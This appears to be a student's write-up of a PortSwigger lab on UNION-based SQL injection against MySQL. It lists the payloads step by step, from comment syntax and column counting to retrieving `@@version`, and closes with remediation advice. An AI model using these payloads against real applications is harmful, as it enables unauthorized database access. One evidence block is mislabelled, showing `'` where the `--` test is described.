# SQL Injection — Querying the Database Type and Version on MySQL and Microsoft

## 1. Lab Information

- **Platform:** PortSwigger Web Security Academy
- **Category:** SQL Injection
- **Lab:** SQL injection attack, querying the database type and version on MySQL and Microsoft
- **Database:** MySQL
- **Status:** Completed

**Lab URL:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft

## 2. Overview

This lab demonstrates how SQL Injection can be used to identify the database management system and retrieve its version information.

The testing involved identifying the SQL injection vulnerability, investigating database-specific comment syntax, determining the number of columns returned by the original query, identifying text-compatible columns, and retrieving the database version using the `@@version` variable.

## 3. Objective

- Identify the SQL injection vulnerability.
- Investigate database-specific SQL comment syntax.
- Determine the number of columns in the original query.
- Identify columns that accept string values.
- Retrieve database version information using `@@version`.
- Understand MySQL-compatible SQL syntax.

## 4. Scope

Testing was performed exclusively against the intentionally vulnerable PortSwigger Web Security Academy lab environment.

## 5. Tools Used

- Burp Suite Community Edition
- Burp Proxy
- Burp Repeater
- Web Browser

## 6. Methodology

### 6.1 Initial Request and SQL Injection Verification

I intercepted the product category request using Burp Suite and sent it to Repeater.

First, I appended a single quote (`'`) to the input parameter.

**Payload:**

```sql
'
```

**Result:** HTTP 500 Internal Server Error.

Next, I tested a SQL comment sequence (`'--`).

**Payload:**

```sql
'--
```

**Result:** HTTP 500 Internal Server Error.

However, the application still returned HTTP 500 Internal Server Error.

Since the previous comment syntax did not remove the error, I considered whether the backend database might be MySQL.

I then tested the MySQL-compatible hash comment character (`#`).

**Payload:**

```sql
'#
```

**Result:** HTTP 200 OK.

This response provided an indication that MySQL-compatible comment syntax was being accepted by the application.

### 6.2 Determining the Number of Columns

Next, I used UNION SELECT statements with different numbers of NULL values to determine the number of columns returned by the original query.

**Test 1 — One NULL value**

```sql
' UNION SELECT NULL#
```

**Result:** HTTP 500 Internal Server Error.

**Test 2 — Two NULL values**

```sql
' UNION SELECT NULL,NULL#
```

**Result:** HTTP 200 OK.

The successful response indicated that the original query returned two columns.

### 6.3 Identifying Text-Compatible Columns

After determining the number of columns, I tested whether both columns could accept string values.

**Test 1 — String in the first column**

```sql
' UNION SELECT 'a',NULL#
```

**Result:** HTTP 200 OK.

**Test 2 — Strings in both columns**

```sql
' UNION SELECT 'a','a'#
```

**Result:** HTTP 200 OK.

Both tests were successful, indicating that both columns accepted string values.

### 6.4 Retrieving the MySQL Database Version

After identifying the text-compatible columns, I referred to the PortSwigger SQL Injection cheat sheet to identify the appropriate syntax for retrieving database version information.

I used the following payload:

```sql
' UNION SELECT @@version,NULL#
```

**Result:** HTTP 200 OK.

The application returned the database version information through the `@@version` variable.

### 6.5 Successful Lab Completion

After retrieving the database version, I captured the final application response showing the version information and the PortSwigger congratulations message.

This confirmed that the lab objective had been achieved.

## 7. Findings

| Finding | Result |
|---|---|
| Vulnerability | SQL Injection |
| Database management system | MySQL |
| Attack technique | UNION-based SQL Injection |
| Comment syntax accepted | `#` |
| Number of columns | 2 |
| First column | Accepts string data |
| Second column | Accepts string data |
| Version information variable | `@@version` |
| Lab status | Completed |

## 8. Evidence

The following screenshots document the complete testing process.

### 8.1 Initial Request

**Screenshot 0 — Initial intercepted request**

![Initial request](evidence/0.png)

### 8.2 SQL Injection Verification

**Screenshot 1 — Single quote test resulting in HTTP 500**

```sql
'
```

![Single quote test](evidence/1.png)

**Screenshot 2 — SQL comment test using `--` resulting in HTTP 500**

```sql
'
```

![Double dash comment test](evidence/2.png)

**Screenshot 3 — MySQL hash comment test resulting in HTTP 200**

```sql
'#
```

![Hash comment test](evidence/3.png)

### 8.3 Determining the Number of Columns

**Screenshot 4 — UNION SELECT with one NULL value**

```sql
' UNION SELECT NULL#
```

![One NULL value test](evidence/4.png)

**Screenshot 5 — UNION SELECT with two NULL values**

```sql
' UNION SELECT NULL,NULL#
```

![Two NULL values test](evidence/5.png)

### 8.4 Identifying Text-Compatible Columns

**Screenshot 6 — Testing a string in the first column**

```sql
' UNION SELECT 'a',NULL#
```

![First column string test](evidence/6.png)

**Screenshot 7 — Testing strings in both columns**

```sql
' UNION SELECT 'a','a'#
```

![Both columns string test](evidence/7.png)

### 8.5 Retrieving Database Version

**Screenshot 8 — Retrieving database version using `@@version`**

```sql
' UNION SELECT @@version,NULL#
```

![Database version retrieval](evidence/8.png)

### 8.6 Lab Completion

**Screenshot 9 — Database version displayed and PortSwigger lab completed**

![Lab completion confirmation](evidence/9.png)

## 9. Impact

In a real-world application, SQL Injection may allow an attacker to retrieve sensitive database information, including database type, version, configuration details, and application data.

Database version disclosure may help an attacker identify the underlying technology and research vulnerabilities that affect the deployed database version.

## 10. Remediation

- Use parameterized queries and prepared statements.
- Avoid dynamically constructing SQL statements using untrusted input.
- Apply appropriate input validation.
- Restrict database account privileges.
- Avoid exposing detailed database errors to users.
- Keep database software updated with security patches.
- Handle SQL comments and special characters safely through proper query parameterization.

## 11. References

- [PortSwigger — SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger — Querying Database Type and Version on MySQL and Microsoft](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft)

## 12. Key Learnings

- Identifying potential SQL Injection vulnerabilities.
- Understanding database-specific SQL comment syntax.
- Understanding MySQL hash comment syntax (`#`).
- Determining the number of columns using UNION SELECT.
- Identifying columns that accept string values.
- Retrieving database version information using `@@version`.
- Comparing database-specific SQL syntax.

**Disclaimer:** All testing was performed in PortSwigger Web Security Academy's authorized lab environment for educational purposes.
